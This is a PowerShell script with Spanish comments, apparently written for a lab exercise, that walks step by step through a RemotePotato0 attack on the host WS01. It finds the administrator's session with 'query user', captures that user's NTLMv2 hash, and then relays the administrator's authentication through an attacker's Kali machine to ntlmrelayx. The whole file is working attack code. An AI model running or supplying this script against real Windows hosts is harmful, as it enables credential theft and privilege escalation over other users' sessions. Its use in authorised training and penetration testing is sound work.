# run-ws01.ps1  (WS01, como empleado1) -- pasos B, C y E del ejercicio RemotePotato0.
param([Parameter(Mandatory=$true)][string]$Kali, [int]$Sesion = 1,
      [string]$Exe = ".\RemotePotato0.exe")
# --- comun a los scripts de PowerShell: ensena cada comando antes de ejecutarlo ---
function Paso([string]$Letra, [string]$Que, [scriptblock]$Cmd) {
    Write-Host "`n[$Letra] $Que" -ForegroundColor Cyan
    Write-Host ("    PS> " + $Cmd.ToString().Trim()) -ForegroundColor Gray
    $r = Read-Host "    Intro para ejecutarlo, s para saltarlo"
    if ($r -ne 's') { & $Cmd }
}
Paso 'B' 'Sesiones abiertas en WS01: el ID de la del administrador es el que pide -s' { query user }
Paso 'C' "Modulo 2: capturar el hash NTLMv2 del usuario de la sesion $Sesion" { & $Exe -m 2 -s $Sesion }
Write-Host "`n[D] Antes del paso E: en Kali, run-attack.sh (socat y ntlmrelayx escuchando)." -ForegroundColor Yellow
Paso 'E' 'Modulo 0: reenviar su autenticacion a ntlmrelayx (por Kali:135 -> WS01:9999)' {
    & $Exe -m 0 -r $Kali -x $Kali -p 9999 -s $Sesion
}
